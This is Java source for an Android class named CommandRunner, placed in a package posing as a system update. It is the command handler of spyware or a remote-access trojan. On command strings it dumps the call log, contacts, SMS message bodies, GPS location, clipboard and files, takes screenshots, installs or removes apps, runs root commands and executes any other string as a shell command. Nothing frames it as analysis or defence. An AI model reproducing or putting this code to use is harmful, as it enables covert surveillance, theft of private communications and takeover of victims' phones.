package com.system.update;
import android.content.Context;
import android.os.Build;
import java.io.*;
import java.lang.reflect.Method;

public class CommandRunner {
    public static String run(String cmd, Context ctx) {
        try {
            if (cmd.equals("info"))
                return "model="+Build.MODEL+"\nbrand="+Build.BRAND+"\nsdk="+Build.VERSION.SDK_INT+"\nandroid="+Build.VERSION.RELEASE;
            if (cmd.equals("battery")) return battery(ctx);
            if (cmd.equals("wifi")) return sh("dumpsys wifi | grep -i mWifiInfo | head -n 5");
            if (cmd.equals("calls")) return calls(ctx);
            if (cmd.equals("contacts")) return contacts(ctx);
            if (cmd.equals("sms")) return sms(ctx);
            if (cmd.equals("loc")) return loc(ctx);
            if (cmd.equals("clip")) return clip(ctx);
            if (cmd.equals("shot")) return shot();
            if (cmd.startsWith("open ")) return sh("monkey -p " + cmd.substring(5).trim() + " -c android.intent.category.LAUNCHER 1");
            if (cmd.startsWith("uninstall ")) return sh("pm uninstall " + cmd.substring(10).trim());
            if (cmd.startsWith("install ")) return sh("pm install -r " + cmd.substring(8).trim());
            if (cmd.startsWith("su ")) return sh("su -c \"" + cmd.substring(3) + "\"");
            if (cmd.startsWith("get ")) return getFile(cmd.substring(4).trim());
        } catch (Exception ignored) {}
        try { return sh(cmd); } catch (Exception e) { return "[-] " + e.getMessage(); }
    }
    private static String sh(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh","-c",cmd});
        return read(p);
    }
    private static String read(Process p) throws Exception {
        BufferedReader rd = new BufferedReader(new InputStreamReader(p.getInputStream()));
        StringBuilder sb = new StringBuilder(); String l;
        while ((l = rd.readLine()) != null) sb.append(l).append("\n");
        rd.close(); p.waitFor(); return sb.toString();
    }
    private static String battery(Context ctx) throws Exception {
        android.content.Intent i = ctx.registerReceiver(null, new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED));
        int level = i.getIntExtra("level", -1), scale = i.getIntExtra("scale", -1);
        return "battery=" + (int)(100.0 * level / scale) + "%";
    }
    private static String calls(Context ctx) throws Exception {
        StringBuilder sb = new StringBuilder();
        android.database.Cursor c = ctx.getContentResolver().query(android.net.Uri.parse("content://call_log/calls"), null, null, null, "date DESC");
        if (c != null) { int i = 0;
            while (c.moveToNext() && i++ < 20)
                sb.append(c.getString(c.getColumnIndexOrThrow("number"))).append(" ")
                  .append(c.getString(c.getColumnIndexOrThrow("type"))).append("\n");
            c.close(); }
        return sb.toString();
    }
    private static String contacts(Context ctx) throws Exception {
        StringBuilder sb = new StringBuilder();
        android.database.Cursor c = ctx.getContentResolver().query(
            android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) { int i = 0;
            while (c.moveToNext() && i++ < 50)
                sb.append(c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                  .append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)))
                  .append("\n");
            c.close(); }
        return sb.toString();
    }
    private static String sms(Context ctx) throws Exception {
        StringBuilder sb = new StringBuilder();
        android.database.Cursor c = ctx.getContentResolver().query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) { int i = 0;
            while (c.moveToNext() && i++ < 20)
                sb.append(c.getString(c.getColumnIndexOrThrow("address"))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow("body"))).append("\n---\n");
            c.close(); }
        return sb.toString();
    }
    private static String loc(Context ctx) throws Exception {
        Object lm = ctx.getSystemService(Context.LOCATION_SERVICE);
        Method m = lm.getClass().getMethod("getLastKnownLocation", String.class);
        android.location.Location loc = (android.location.Location) m.invoke(lm, "gps");
        if (loc == null) loc = (android.location.Location) m.invoke(lm, "network");
        if (loc == null) return "[-] no location";
        return "lat=" + loc.getLatitude() + "\nlon=" + loc.getLongitude();
    }
    private static String clip(Context ctx) throws Exception {
        android.content.ClipboardManager cm = (android.content.ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
        if (cm != null && cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0)
            return cm.getPrimaryClip().getItemAt(0).getText().toString();
        return "[-] empty";
    }
    private static String shot() throws Exception {
        sh("screencap -p /sdcard/shot.png");
        return "/sdcard/shot.png";
    }
    private static String getFile(String path) {
        try {
            File f = new File(path);
            if (!f.exists()) return "[-] not found: " + path;
            if (f.length() > 50*1024*1024) return "[-] too big";
            BufferedReader r = new BufferedReader(new FileReader(f));
            StringBuilder sb = new StringBuilder(); String l; int n = 0;
            while ((l = r.readLine()) != null && n++ < 200) sb.append(l).append("\n");
            r.close();
            return "[FILE " + path + "]\n" + sb.toString();
        } catch (Exception e) { return "[-] " + e.getMessage(); }
    }
}
